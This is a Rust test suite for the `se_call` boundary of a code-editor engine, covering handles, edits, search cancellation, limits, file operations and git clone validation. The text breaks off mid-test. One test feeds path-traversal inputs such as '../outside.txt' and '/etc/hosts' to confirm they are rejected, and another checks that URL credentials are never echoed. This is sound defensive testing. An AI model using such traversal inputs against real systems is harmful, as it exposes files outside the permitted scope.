//! The `se_call` boundary. Every test holds `SERIAL`: the registry and its limits are global to
//! the process, and the limit tests fill them.
#![allow(unsafe_code)]
use senko_code_bridge::{SeResult, se_call};
use serde_json::{Value, json};
use std::{
    fs,
    path::Path,
    sync::{
        Arc, Mutex, MutexGuard,
        atomic::{AtomicBool, Ordering},
    },
};
use tempfile::TempDir;

const OPEN_PROJECT: u32 = 1;
const CLOSE_PROJECT: u32 = 2;
const RELEASE: u32 = 3;
const OPEN_FILE: u32 = 4;
const CLOSE_FILE: u32 = 5;
const INFO: u32 = 6;
const LINES: u32 = 7;
const EDIT: u32 = 8;
const UNDO: u32 = 9;
const REDO: u32 = 10;
const SAVE: u32 = 11;
const LIST_DIR: u32 = 12;
const RESCAN: u32 = 13;
const CREATE: u32 = 14;
const RENAME: u32 = 15;
const DELETE: u32 = 16;
const SEARCH: u32 = 17;
const SEARCH_CANCEL: u32 = 18;
const REPLACE_ALL: u32 = 19;
const BRACKET: u32 = 20;
const FOLDS: u32 = 21;
const EXPAND_SELECTION: u32 = 22;
const CLONE_START: u32 = 23;
const CLONE_POLL: u32 = 24;
const CLONE_CANCEL: u32 = 25;
const COMMAND: u32 = 26;
const FIND: u32 = 27;
const FIND_FILES: u32 = 28;
const SEARCH_START: u32 = 29;
const SEARCH_POLL: u32 = 30;
const SEARCH_STOP: u32 = 31;
const SAVE_COPY: u32 = 32;
const TEXT_DIFF: u32 = 40;
const CLASSIFY_COMMAND: u32 = 41;
const GIT_STATUS: u32 = 95;
const GIT_DIFF: u32 = 96;
const GIT_STAGE: u32 = 97;
const GIT_UNSTAGE: u32 = 98;
const GIT_COMMIT: u32 = 99;
const GIT_BRANCHES: u32 = 100;
const GIT_BRANCH_CREATE: u32 = 101;
const GIT_CHECKOUT: u32 = 102;
const GIT_STASH: u32 = 103;
const GIT_LOG: u32 = 104;
const GIT_REMOTES: u32 = 105;

const OK: u32 = 0;
const INVALID: u32 = 1;
const HANDLE: u32 = 2;
const STALE: u32 = 3;
const LIMIT: u32 = 4;
const IO: u32 = 5;
const DISK_CHANGED: u32 = 6;

static SERIAL: Mutex<()> = Mutex::new(());

fn serial() -> MutexGuard<'static, ()> {
    SERIAL.lock().unwrap_or_else(|e| e.into_inner())
}

fn raw(action: u32, project: u64, revision: u64, bytes: *const u8, len: usize) -> SeResult {
    // SAFETY: callers pass null with any length (rejected unread) or a live slice and its length.
    unsafe { se_call(action, project, revision, bytes, len) }
}

fn release(buffer: u64) -> u32 {
    raw(RELEASE, buffer, 0, std::ptr::null(), 0).status
}

/// A call's result with its bytes copied out and its buffer released.
struct Out {
    status: u32,
    project: u64,
    revision: u64,
    bytes: Vec<u8>,
}

impl Out {
    fn json(&self) -> Value {
        serde_json::from_slice(&self.bytes).expect("output is JSON")
    }
}

fn call(action: u32, project: u64, revision: u64, input: &[u8]) -> Out {
    let (ptr, len) = if input.is_empty() {
        (std::ptr::null(), 0)
    } else {
        (input.as_ptr(), input.len())
    };
    let r = raw(action, project, revision, ptr, len);
    let bytes = if r.len == 0 {
        Vec::new()
    } else {
        // SAFETY: the buffer stays valid until the release below.
        unsafe { std::slice::from_raw_parts(r.data, r.len) }.to_vec()
    };
    if r.buffer != 0 {
        assert_eq!(release(r.buffer), OK);
    }
    Out {
        status: r.status,
        project: r.project,
        revision: r.revision,
        bytes,
    }
}

fn send(action: u32, project: u64, revision: u64, input: Value) -> Out {
    call(
        action,
        project,
        revision,
        &serde_json::to_vec(&input).unwrap(),
    )
}

/// A temporary project folder (`root/`) and trash (`trash/`), closed when dropped.
struct Project {
    id: u64,
    dir: TempDir,
}

impl Project {
    fn new(files: &[(&str, &str)]) -> Self {
        let dir = TempDir::new().unwrap();
        fs::create_dir(dir.path().join("root")).unwrap();
        fs::create_dir(dir.path().join("trash")).unwrap();
        for (path, text) in files {
            let path = dir.path().join("root").join(path);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, text).unwrap();
        }
        let id = open_project(dir.path()).unwrap();
        Self { id, dir }
    }

    fn root(&self) -> std::path::PathBuf {
        self.dir.path().join("root")
    }

    fn open(&self, path: &str) -> (u64, u64) {
        let out = send(OPEN_FILE, self.id, 0, json!({"path": path}));
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        let info = out.json();
        assert_eq!(info["revision"].as_u64().unwrap(), out.revision);
        (info["buffer"].as_u64().unwrap(), out.revision)
    }

    fn text(&self, buffer: u64) -> Vec<String> {
        let out = send(
            LINES,
            self.id,
            0,
            json!({"buffer": buffer, "first": 0, "count": 1000}),
        );
        assert_eq!(out.status, OK);
        out.json()["lines"]
            .as_array()
            .unwrap()
            .iter()
            .map(|l| l["text"].as_str().unwrap().to_string())
            .collect()
    }

    fn search(&self, pattern: &str) -> Value {
        let out = send(SEARCH, self.id, 0, json!({"query": {"pattern": pattern}}));
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        out.json()
    }
}

impl Drop for Project {
    fn drop(&mut self) {
        call(CLOSE_PROJECT, self.id, 0, &[]);
    }
}

fn open_project(dir: &Path) -> Result<u64, u32> {
    let input = json!({
        "root": dir.join("root").to_str().unwrap(),
        "trash": dir.join("trash").to_str().unwrap(),
        // Not made until a test writes a copy there.
        "recovery": dir.join("recovery").to_str().unwrap(),
    });
    let out = send(OPEN_PROJECT, 0, 0, input);
    if out.status == OK {
        assert_ne!(out.project, 0);
        Ok(out.project)
    } else {
        Err(out.status)
    }
}

fn insert(at: (u32, u32), text: &str) -> Value {
    json!({"start": {"line": at.0, "col": at.1}, "end": {"line": at.0, "col": at.1}, "text": text})
}

#[test]
fn null_with_zero_len_is_ok() {
    let _s = serial();
    let p = Project::new(&[]);
    assert_eq!(raw(SEARCH_CANCEL, p.id, 0, std::ptr::null(), 0).status, OK);
    assert_eq!(raw(CLOSE_PROJECT, p.id, 0, std::ptr::null(), 0).status, OK);
}

#[test]
fn null_with_nonzero_len_is_invalid() {
    let _s = serial();
    let p = Project::new(&[]);
    for (action, len) in [(OPEN_PROJECT, 1), (OPEN_FILE, 1), (LIST_DIR, usize::MAX)] {
        let r = raw(action, p.id, 0, std::ptr::null(), len);
        assert_eq!(r.status, INVALID);
        assert_eq!(r.buffer, 0);
    }
    // Actions that take no input refuse bytes.
    let bytes = b"{}";
    for action in [CLOSE_PROJECT, RELEASE, SEARCH_CANCEL] {
        assert_eq!(
            raw(action, p.id, 0, bytes.as_ptr(), bytes.len()).status,
            INVALID
        );
    }
    // An empty input to an action that needs JSON is not JSON.
    assert_eq!(call(LIST_DIR, p.id, 0, &[]).status, INVALID);
}

#[test]
fn unknown_action_is_invalid() {
    let _s = serial();
    // 33 is the first action past SE_SAVE_COPY; 39 the last before SE_TEXT_DIFF, 42 the first
    // after SE_CLASSIFY_COMMAND; 63 one of the reserved language-server numbers, 78 the first
    // past SE_LSP_SYNC_RESTART.
    for action in [0, 33, 39, 42, 63, 78, 90, u32::MAX] {
        assert_eq!(call(action, 1, 0, &[]).status, INVALID, "{action}");
    }
}

#[test]
fn unknown_project_is_handle_error() {
    let _s = serial();
    assert_eq!(
        send(LIST_DIR, u64::MAX, 0, json!({"path": ""})).status,
        HANDLE
    );
    assert_eq!(call(CLOSE_PROJECT, u64::MAX, 0, &[]).status, HANDLE);
    assert_eq!(call(SEARCH_CANCEL, u64::MAX, 0, &[]).status, HANDLE);
    let p = Project::new(&[("a.txt", "a\n")]);
    let (buffer, _) = p.open("a.txt");
    // A buffer id that was never handed out, and one that was closed.
    assert_eq!(
        send(INFO, p.id, 0, json!({"buffer": u64::MAX})).status,
        HANDLE
    );
    assert_eq!(
        send(CLOSE_FILE, p.id, 0, json!({"buffer": buffer})).status,
        OK
    );
    assert_eq!(
        send(INFO, p.id, 0, json!({"buffer": buffer})).status,
        HANDLE
    );
    assert_eq!(call(CLOSE_PROJECT, p.id, 0, &[]).status, OK);
    assert_eq!(send(LIST_DIR, p.id, 0, json!({"path": ""})).status, HANDLE);
}

#[test]
fn stale_edit_is_stale() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "one\n")]);
    let (buffer, rev) = p.open("a.txt");
    let edit = json!({"buffer": buffer, "edits": [insert((0, 0), "zero ")]});
    let stale = send(EDIT, p.id, rev + 1, edit.clone());
    assert_eq!(stale.status, STALE);
    assert_eq!(stale.revision, rev);
    assert_eq!(p.text(buffer), ["one", ""]);
    let done = send(EDIT, p.id, rev, edit.clone());
    assert_eq!((done.status, done.revision), (OK, rev + 1));
    assert_eq!(p.text(buffer), ["zero one", ""]);
    // The old revision is stale now, for edits and for undo.
    assert_eq!(send(EDIT, p.id, rev, edit).status, STALE);
    assert_eq!(
        send(UNDO, p.id, rev, json!({"buffer": buffer})).status,
        STALE
    );
    assert_eq!(p.text(buffer), ["zero one", ""]);
}

#[test]
fn bad_utf8_json_is_invalid() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "a\n")]);
    for input in [
        b"{\"path\":\"\xff\"}".as_slice(),
        b"\xff\xfe",
        b"not json",
        b"{\"path\":\"a.txt\",\"extra\":1}",
        b"{\"path\":7}",
    ] {
        let out = call(OPEN_FILE, p.id, 0, input);
        assert_eq!(out.status, INVALID, "{}", String::from_utf8_lossy(input));
        assert!(!out.bytes.is_empty(), "errors carry text");
    }
}

#[test]
fn buffer_limit_returns_limit() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "a\n")]);
    let input = br#"{"path":""}"#;
    let held: Vec<SeResult> = (0..64)
        .map(|_| raw(LIST_DIR, p.id, 0, input.as_ptr(), input.len()))
        .collect();
    assert!(held.iter().all(|r| r.status == OK && r.buffer != 0));
    assert_eq!(
        raw(LIST_DIR, p.id, 0, input.as_ptr(), input.len()).status,
        LIMIT
    );
    // A mutation is refused before it runs when its output has no room.
    assert_eq!(
        send(CREATE, p.id, 0, json!({"path": "b.txt"})).status,
        LIMIT
    );
    assert!(!p.root().join("b.txt").exists());
    for r in &held {
        assert_eq!(release(r.buffer), OK);
    }
    assert_eq!(send(LIST_DIR, p.id, 0, json!({"path": ""})).status, OK);
}

#[test]
fn project_limit_returns_limit() {
    let _s = serial();
    let mut projects: Vec<Project> = (0..8).map(|_| Project::new(&[])).collect();
    let extra = TempDir::new().unwrap();
    fs::create_dir(extra.path().join("root")).unwrap();
    fs::create_dir(extra.path().join("trash")).unwrap();
    assert_eq!(open_project(extra.path()), Err(LIMIT));
    projects.pop();
    let id = open_project(extra.path()).unwrap();
    assert_eq!(call(CLOSE_PROJECT, id, 0, &[]).status, OK);
}

#[test]
fn release_twice_is_handle_error() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "a\n")]);
    let input = br#"{"path":""}"#;
    let r = raw(LIST_DIR, p.id, 0, input.as_ptr(), input.len());
    assert_eq!(r.status, OK);
    assert_eq!(release(r.buffer), OK);
    assert_eq!(release(r.buffer), HANDLE);
    assert_eq!(release(0), HANDLE);
    // A project id is not a buffer id.
    assert_eq!(release(p.id), HANDLE);
}

/// A project of 4000 small files, each with one "needle", plus `main.rs` to edit.
fn big_project() -> Project {
    let names: Vec<String> = (0..4000).map(|i| format!("d{}/f{i}.txt", i % 40)).collect();
    let mut files: Vec<(&str, &str)> = names
        .iter()
        .map(|n| (n.as_str(), "a needle here\n"))
        .collect();
    files.push(("main.rs", "fn main() {}\n"));
    Project::new(&files)
}

/// `SE_SEARCH` for "needle" on another thread: its status and, on success, its JSON.
fn search_thread(id: u64) -> std::thread::JoinHandle<(u32, Value)> {
    std::thread::spawn(move || {
        let out = send(SEARCH, id, 0, json!({"query": {"pattern": "needle"}}));
        let value = if out.status == OK {
            out.json()
        } else {
            Value::Null
        };
        (out.status, value)
    })
}

/// Sends `SE_SEARCH_CANCEL` until `done` is set.
fn cancel_until(id: u64, done: Arc<AtomicBool>) -> std::thread::JoinHandle<()> {
    std::thread::spawn(move || {
        while !done.load(Ordering::Acquire) {
            assert_eq!(call(SEARCH_CANCEL, id, 0, &[]).status, OK);
            std::thread::yield_now();
        }
    })
}

#[test]
fn search_cancel_from_second_thread() {
    let _s = serial();
    let p = big_project();
    let done = Arc::new(AtomicBool::new(false));
    let canceller = cancel_until(p.id, done.clone());
    let cancelled = p.search("needle");
    done.store(true, Ordering::Release);
    canceller.join().unwrap();
    assert_eq!(cancelled["truncated"], true);
    assert!(cancelled["matches"].as_array().unwrap().len() < 4000);
    // A cancel reaches only searches that were running: the next one completes.
    let full = p.search("needle");
    assert_eq!(full["truncated"], false);
    assert_eq!(full["matches"].as_array().unwrap().len(), 4000);
}

#[test]
fn project_answers_while_a_search_runs() {
    let _s = serial();
    let p = big_project();
    let (buffer, mut rev) = p.open("main.rs");
    // How long a whole search takes here, so "late in the search" needs no fixed sleep.
    let timed = std::time::Instant::now();
    assert_eq!(p.search("needle")["truncated"], false);
    let late = timed.elapsed() / 4;
    let started = std::time::Instant::now();
    let searching = search_thread(p.id);
    // Lines and edits keep completing late into the search. Were the search holding the
    // project, every call after it started would wait for its end.
    let mut during = 0;
    while !searching.is_finished() {
        let lines = send(
            LINES,
            p.id,
            0,
            json!({"buffer": buffer, "first": 0, "count": 5}),
        );
        assert_eq!(lines.status, OK);
        let edit = json!({"buffer": buffer, "edits": [insert((0, 0), " ")]});
        let edited = send(EDIT, p.id, rev, edit);
        assert_eq!(edited.status, OK);
        rev = edited.revision;
        if started.elapsed() > late && !searching.is_finished() {
            during += 1;
        }
        // Paced, so the loop never starves the search of the workspace lock it briefly takes.
        std::thread::sleep(std::time::Duration::from_millis(1));
    }
    let (status, found) = searching.join().unwrap();
    assert_eq!(status, OK);
    assert_eq!(found["truncated"], false);
    assert_eq!(found["matches"].as_array().unwrap().len(), 4000);
    assert!(
        during >= 3,
        "only {during} edits finished late in the search"
    );
}

#[test]
fn a_cancel_stops_every_running_search_of_its_project() {
    let _s = serial();
    let p = big_project();
    let other = big_project();
    let timed = std::time::Instant::now();
    assert_eq!(p.search("needle")["truncated"], false);
    let quarter = timed.elapsed() / 4;
    let (first, second, elsewhere) = (
        search_thread(p.id),
        search_thread(p.id),
        search_thread(other.id),
    );
    // One cancel, a quarter of a whole search after they started: both of p's are running.
    std::thread::sleep(quarter);
    assert_eq!(call(SEARCH_CANCEL, p.id, 0, &[]).status, OK);
    for (status, found) in [first.join().unwrap(), second.join().unwrap()] {
        assert_eq!(status, OK);
        assert_eq!(found["truncated"], true);
        assert!(found["matches"].as_array().unwrap().len() < 4000);
    }
    // The other project's search overlapped with the cancel and was not touched.
    let (status, found) = elsewhere.join().unwrap();
    assert_eq!((status, &found["truncated"]), (OK, &json!(false)));
    // A search started after the cancel completes.
    assert_eq!(p.search("needle")["truncated"], false);
}

/// A search held at its third file while its project is closed stops there: it returns the
/// two files it had done, marked incomplete. No timing is involved.
#[test]
fn closing_a_project_stops_its_search() {
    let _s = serial();
    let names: Vec<String> = (0..40).map(|i| format!("f{i:02}.txt")).collect();
    let files: Vec<(&str, &str)> = names
        .iter()
        .map(|n| (n.as_str(), "a needle here\n"))
        .collect();
    let p = Project::new(&files);
    let request = json!({"query": {"pattern": "needle"}});
    let searching = held_at_nth("search", 3, SEARCH, p.id, 0, request);
    assert_eq!(call(CLOSE_PROJECT, p.id, 0, &[]).status, OK);
    let found = searching.finish();
    assert_eq!(found.status, OK);
    let found = found.json();
    assert_eq!(found["truncated"], true);
    let paths: Vec<&str> = found["matches"]
        .as_array()
        .unwrap()
        .iter()
        .map(|m| m["path"].as_str().unwrap())
        .collect();
    assert_eq!(paths, ["f00.txt", "f01.txt"]);
    assert_eq!(send(LIST_DIR, p.id, 0, json!({"path": ""})).status, HANDLE);
}

#[test]
fn workspaces_are_separate() {
    let _s = serial();
    let a = Project::new(&[("alpha.txt", "shared word\n")]);
    let b = Project::new(&[("beta.txt", "shared word\n")]);
    let (in_a, rev_a) = a.open("alpha.txt");
    let (in_b, rev_b) = b.open("beta.txt");
    assert_ne!(in_a, in_b);
    for (project, foreign) in [(a.id, in_b), (b.id, in_a)] {
        assert_eq!(
            send(INFO, project, 0, json!({"buffer": foreign})).status,
            HANDLE
        );
        let edit = json!({"buffer": foreign, "edits": [insert((0, 0), "x")]});
        assert_eq!(send(EDIT, project, 1, edit).status, HANDLE);
        assert_eq!(
            send(UNDO, project, 1, json!({"buffer": foreign})).status,
            HANDLE
        );
    }
    // An edit and its undo in one project leave the other's buffer and history alone.
    let edit = json!({"buffer": in_a, "edits": [insert((0, 0), "a ")]});
    assert_eq!(send(EDIT, a.id, rev_a, edit).status, OK);
    assert_eq!(b.text(in_b), ["shared word", ""]);
    assert_eq!(
        send(UNDO, b.id, rev_b, json!({"buffer": in_b})).status,
        INVALID
    );
    assert_eq!(a.text(in_a), ["a shared word", ""]);
    // Search sees only its own project's files, and a cancel in one never stops the other.
    let paths = |v: &Value| -> Vec<String> {
        v["matches"]
            .as_array()
            .unwrap()
            .iter()
            .map(|m| m["path"].as_str().unwrap().to_string())
            .collect()
    };
    assert_eq!(call(SEARCH_CANCEL, a.id, 0, &[]).status, OK);
    assert_eq!(paths(&a.search("shared")), ["alpha.txt"]);
    assert_eq!(paths(&b.search("shared")), ["beta.txt"]);
}

#[test]
fn paths_are_confined_at_the_abi() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "a\n")]);
    fs::write(p.dir.path().join("outside.txt"), "secret\n").unwrap();
    for path in ["../outside.txt", "/etc/hosts", ""] {
        assert_eq!(
            send(OPEN_FILE, p.id, 0, json!({"path": path})).status,
            INVALID,
            "{path}"
        );
        assert_eq!(
            send(CREATE, p.id, 0, json!({"path": format!("{path}/x")})).status,
            INVALID
        );
    }
    assert_eq!(
        send(LIST_DIR, p.id, 0, json!({"path": ".."})).status,
        INVALID
    );
    assert_eq!(
        send(DELETE, p.id, 0, json!({"path": "../outside.txt"})).status,
        INVALID
    );
    assert!(p.dir.path().join("outside.txt").exists());
    // Only SE_OPEN_PROJECT takes absolute paths, and both must be absolute.
    let out = send(OPEN_PROJECT, 0, 0, json!({"root": "root", "trash": "/tmp"}));
    assert_eq!(out.status, INVALID);
}

#[test]
fn project_actions_round_trip() {
    let _s = serial();
    let p = Project::new(&[
        ("src/main.rs", "fn main() {\n    let x = (1 + 2);\n}\n"),
        ("notes.txt", "todo: one\n"),
    ]);
    let (main, rev) = p.open("src/main.rs");
    let (again, _) = p.open("src/main.rs");
    assert_eq!(again, main, "an open file keeps its buffer");

    let info = send(INFO, p.id, 0, json!({"buffer": main}));
    assert_eq!(info.status, OK);
    let info = info.json();
    assert_eq!(info["path"], "src/main.rs");
    assert_eq!(info["kind"], "text");
    assert_eq!(info["lineCount"], 4);
    assert_eq!(info["lineEnding"], "lf");
    assert_eq!(info["dirty"], false);
    assert_eq!(info["language"], "rust");

    // Lines carry spans; the scope names come with the project's first SE_LINES only.
    let first = send(
        LINES,
        p.id,
        0,
        json!({"buffer": main, "first": 0, "count": 2}),
    )
    .json();
    let scopes = first["scopes"].as_array().unwrap();
    assert!(scopes.iter().any(|s| s == "keyword"));
    let line = &first["lines"][0];
    assert_eq!(line["text"], "fn main() {");
    let span = &line["spans"][0];
    assert_eq!(span.as_array().unwrap().len(), 3);
    let scope = span[2].as_u64().unwrap() as usize;
    assert_eq!(scopes[scope], "keyword");
    let next = send(
        LINES,
        p.id,
        0,
        json!({"buffer": main, "first": 1, "count": 1}),
    )
    .json();
    // Every answer names the scopes, the same list.
    assert_eq!(next["scopes"], first["scopes"]);
    assert_eq!(next["lines"][0]["text"], "    let x = (1 + 2);");

    let bracket = send(
        BRACKET,
        p.id,
        0,
        json!({"buffer": main, "at": {"line": 1, "col": 12}}),
    );
    assert_eq!(bracket.status, OK);
    assert_eq!(bracket.json()["match"], json!({"line": 1, "col": 18}));
    let folds = send(FOLDS, p.id, 0, json!({"buffer": main}));
    assert_eq!(folds.json(), json!([[0, 2]]));
    let grow =
        json!({"buffer": main, "start": {"line": 1, "col": 13}, "end": {"line": 1, "col": 13}});
    let grown = send(EXPAND_SELECTION, p.id, 0, grow).json();
    assert_eq!(grown["start"]["line"], 1);
    assert!(grown["start"]["col"].as_u64().unwrap() <= 13);
    assert!(grown["end"]["col"].as_u64().unwrap() > 13);

    // Edit, undo and redo with revisions; senko-origin edits are accepted.
    let edit = json!({"buffer": main, "edits": [insert((0, 0), "// hi\n")], "origin": "senko"});
    let edited = send(EDIT, p.id, rev, edit);
    assert_eq!((edited.status, edited.revision), (OK, rev + 1));
    let undone = send(UNDO, p.id, rev + 1, json!({"buffer": main}));
    assert_eq!((undone.status, undone.revision), (OK, rev + 2));
    let redone = send(REDO, p.id, rev + 2, json!({"buffer": main}));
    assert_eq!((redone.status, redone.revision), (OK, rev + 3));
    assert_eq!(
        send(INFO, p.id, 0, json!({"buffer": main})).json()["dirty"],
        true
    );
    assert_eq!(send(SAVE, p.id, 0, json!({"buffer": main})).status, OK);
    assert!(
        fs::read_to_string(p.root().join("src/main.rs"))
            .unwrap()
            .starts_with("// hi\n")
    );

    // Tree: list, create, rename (open files follow), rescan, delete (open files close).
    let listed = send(LIST_DIR, p.id, 0, json!({"path": ""})).json();
    assert_eq!(
        listed[0],
        json!({"path": "src", "dir": true, "ignored": false})
    );
    assert_eq!(listed[1]["path"], "notes.txt");
    assert_eq!(
        send(RESCAN, p.id, 0, json!({"dirs": [""]})).json(),
        json!([])
    );
    assert_eq!(
        send(CREATE, p.id, 0, json!({"path": "lib", "dir": true})).status,
        OK
    );
    assert_eq!(
        send(CREATE, p.id, 0, json!({"path": "lib/a.rs"})).status,
        OK
    );
    assert_eq!(
        send(CREATE, p.id, 0, json!({"path": "lib/a.rs"})).status,
        INVALID
    );
    fs::write(p.root().join("outside-made.txt"), "x").unwrap();
    let changes = send(RESCAN, p.id, 0, json!({"dirs": [""]})).json();
    assert_eq!(
        changes,
        json!([{"kind": "created", "path": "outside-made.txt"}])
    );
    let (notes, _) = p.open("notes.txt");
    let moved = send(
        RENAME,
        p.id,
        0,
        json!({"from": "notes.txt", "to": "lib/notes.txt"}),
    );
    assert_eq!(moved.status, OK);
    assert_eq!(
        send(INFO, p.id, 0, json!({"buffer": notes})).json()["path"],
        "lib/notes.txt"
    );

    // Replace across files: the open one changes as an unsaved edit, the closed one on disk.
    fs::write(p.root().join("lib/a.rs"), "// todo: two\n").unwrap();
    let replace = json!({
        "query": {"pattern": "todo", "caseSensitive": true},
        "replacement": "done",
        "files": ["lib/notes.txt", "lib/a.rs"],
    });
    let replaced = send(REPLACE_ALL, p.id, 0, replace);
    assert_eq!(
        replaced.status,
        OK,
        "{}",
        String::from_utf8_lossy(&replaced.bytes)
    );
    let replaced = replaced.json();
    let notes_rev = send(INFO, p.id, 0, json!({"buffer": notes})).json()["revision"].clone();
    let open_file = replaced
        .as_array()
        .unwrap()
        .iter()
        .find(|entry| entry["path"] == "lib/notes.txt")
        .expect("the open file is listed");
    assert_eq!(
        (&open_file["revision"], &open_file["buffer"]),
        (&notes_rev, &json!(notes))
    );
    assert_eq!(
        open_file["changed"]["removed"],
        open_file["changed"]["inserted"]
    );
    assert_eq!(open_file.as_object().unwrap().len(), 4);
    assert!(
        replaced
            .as_array()
            .unwrap()
            .contains(&json!({"path": "lib/a.rs", "revision": 0}))
    );
    assert_eq!(p.text(notes), ["done: one", ""]);
    assert_eq!(
        fs::read_to_string(p.root().join("lib/a.rs")).unwrap(),
        "// done: two\n"
    );

    let deleted = send(DELETE, p.id, 0, json!({"path": "lib"}));
    assert_eq!(deleted.status, OK);
    assert_eq!(deleted.json(), json!({"closed": [notes]}));
    assert_eq!(send(INFO, p.id, 0, json!({"buffer": notes})).status, HANDLE);
    assert!(p.dir.path().join("trash/root/lib/notes.txt").exists());

    assert_eq!(
        send(CLOSE_FILE, p.id, 0, json!({"buffer": main})).status,
        OK
    );
    assert_eq!(
        send(CLOSE_FILE, p.id, 0, json!({"buffer": main})).status,
        HANDLE
    );
}

#[test]
fn disk_and_io_failures_have_their_own_statuses() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "one\n")]);
    let (buffer, rev) = p.open("a.txt");
    let edit = json!({"buffer": buffer, "edits": [insert((0, 0), "x")]});
    assert_eq!(send(EDIT, p.id, rev, edit).status, OK);
    std::thread::sleep(std::time::Duration::from_millis(20));
    fs::write(p.root().join("a.txt"), "changed elsewhere, longer\n").unwrap();
    assert_eq!(
        send(SAVE, p.id, 0, json!({"buffer": buffer})).status,
        DISK_CHANGED
    );
    assert_eq!(
        send(SAVE, p.id, 0, json!({"buffer": buffer, "force": true})).status,
        OK
    );
    assert_eq!(
        fs::read_to_string(p.root().join("a.txt")).unwrap(),
        "xone\n"
    );
    // Renaming something that is not there is an I/O failure.
    let out = send(
        RENAME,
        p.id,
        0,
        json!({"from": "missing.txt", "to": "b.txt"}),
    );
    assert_eq!(out.status, IO);
}

fn clone_start(input: Value) -> Out {
    send(CLONE_START, 0, 0, input)
}

fn wait_clone(id: u64) -> Value {
    let start = std::time::Instant::now();
    loop {
        let out = send(CLONE_POLL, 0, 0, json!({"clone": id}));
        assert_eq!(out.status, OK);
        let state = out.json();
        if state["phase"] == "done" || state["phase"] == "failed" {
            return state;
        }
        assert!(
            start.elapsed().as_secs() < 60,
            "clone never finished: {state}"
        );
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
}

#[test]
fn clone_start_requires_https_json() {
    let _s = serial();
    let parent = TempDir::new().unwrap();
    let parent_str = parent.path().to_str().unwrap();
    for url in [
        "http://x/y",
        "file:///etc",
        "ssh://git@x/y",
        "git@x:y",
        "https://",
    ] {
        let out = clone_start(json!({"url": url, "parent": parent_str, "name": "p", "depth": 50}));
        assert_eq!(out.status, INVALID, "{url}");
    }
    // Not JSON, an unknown field, a missing field, no bytes at all.
    assert_eq!(call(CLONE_START, 0, 0, b"https://x/y").status, INVALID);
    let extra = json!({"url": "https://x/y", "parent": parent_str, "name": "p", "token": "t"});
    assert_eq!(clone_start(extra).status, INVALID);
    assert_eq!(
        clone_start(json!({"url": "https://x/y", "name": "p"})).status,
        INVALID
    );
    assert_eq!(call(CLONE_START, 0, 0, &[]).status, INVALID);
    // Clone inputs are at most 16 KiB.
    let big = vec![b' '; (16 << 10) + 1];
    for action in [CLONE_START, CLONE_POLL, CLONE_CANCEL] {
        assert_eq!(call(action, 0, 0, &big).status, INVALID);
    }
    // Poll and cancel take {"clone": n} only.
    assert_eq!(
        send(CLONE_POLL, 0, 0, json!({"clone": 1, "x": 1})).status,
        INVALID
    );
    assert_eq!(call(CLONE_CANCEL, 0, 0, &[]).status, INVALID);
    assert!(fs::read_dir(parent.path()).unwrap().next().is_none());
}

#[test]
fn clone_poll_unknown_is_handle() {
    let _s = serial();
    for action in [CLONE_POLL, CLONE_CANCEL] {
        assert_eq!(
            send(action, 0, 0, json!({"clone": u64::MAX})).status,
            HANDLE
        );
        assert_eq!(send(action, 0, 0, json!({"clone": 0})).status, HANDLE);
    }
}

#[test]
fn clone_cancel_is_idempotent() {
    let _s = serial();
    let parent = TempDir::new().unwrap();
    // Nothing listens on the discard port, so the clone fails without leaving the machine.
    let out = clone_start(json!({
        "url": "https://127.0.0.1:9/repo.git",
        "parent": parent.path().to_str().unwrap(),
        "name": "p",
    }));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let id = out.json()["clone"].as_u64().unwrap();
    let first = send(CLONE_CANCEL, 0, 0, json!({"clone": id}));
    assert_eq!(first.status, OK);
    assert!(first.json()["phase"].is_string());
    let state = wait_clone(id);
    assert_eq!(state["phase"], "failed");
    assert!(state["failure"].is_string(), "{state}");
    assert!(state["path"].is_null());
    for _ in 0..2 {
        let again = send(CLONE_CANCEL, 0, 0, json!({"clone": id}));
        assert_eq!(again.status, OK);
        assert_eq!(again.json(), state);
    }
    assert_eq!(send(CLONE_POLL, 0, 0, json!({"clone": id})).json(), state);
    assert!(fs::read_dir(parent.path()).unwrap().next().is_none());
}

#[test]
fn clone_parent_must_be_absolute() {
    let _s = serial();
    for parent in ["relative/dir", "", "./x"] {
        let out =
            clone_start(json!({"url": "https://example.com/a.git", "parent": parent, "name": "p"}));
        assert_eq!(out.status, INVALID, "{parent}");
    }
}

#[test]
fn clone_never_echoes_url_userinfo() {
    let _s = serial();
    let parent = TempDir::new().unwrap();
    let parent = parent.path().to_str().unwrap();
    for input in [
        json!({"url": "https://alice:pw@x/y", "parent": parent, "name": "p"}),
        json!({"url": "https://alice:pw@x/y", "parent": parent, "name": "p", "depth": "pw"}),
        json!({"url": "https://alice:pw@x/y", "parent": "rel", "name": "p"}),
        json!({"url": "http://alice:pw@x/y", "parent": parent, "name": "p"}),
        json!({"url": "https://alice:pw@x/y", "parent": parent, "name": "p", "pw": 1}),
    ] {
        let out = clone_start(input);
        assert_eq!(out.status, INVALID);
        let text = String::from_utf8_lossy(&out.bytes);
        assert!(!text.is_empty());
        assert!(!text.contains("pw") && !text.contains("alice"), "{text}");
    }
}

#[test]
fn clone_start_without_output_room_starts_nothing() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "a\n")]);
    let parent = TempDir::new().unwrap();
    let input = br#"{"path":""}"#;
    let held: Vec<SeResult> = (0..64)
        .map(|_| raw(LIST_DIR, p.id, 0, input.as_ptr(), input.len()))
        .collect();
    assert!(held.iter().all(|r| r.status == OK && r.buffer != 0));
    // A valid request that would start a clone, refused because its answer has no room.
    let out = clone_start(json!({
        "url": "https://127.0.0.1:9/repo.git",
        "parent": parent.path().to_str().unwrap(),
        "name": "p",
    }));
    assert_eq!(out.status, LIMIT);
    assert_eq!(
        senko_code_engine::clone::running(),
        0,
        "a clone was left running"
    );
    assert!(fs::read_dir(parent.path()).unwrap().next().is_none());
    for r in &held {
        assert_eq!(release(r.buffer), OK);
    }
    // With room again, the same request starts and answers with its id.
    let out = clone_start(json!({
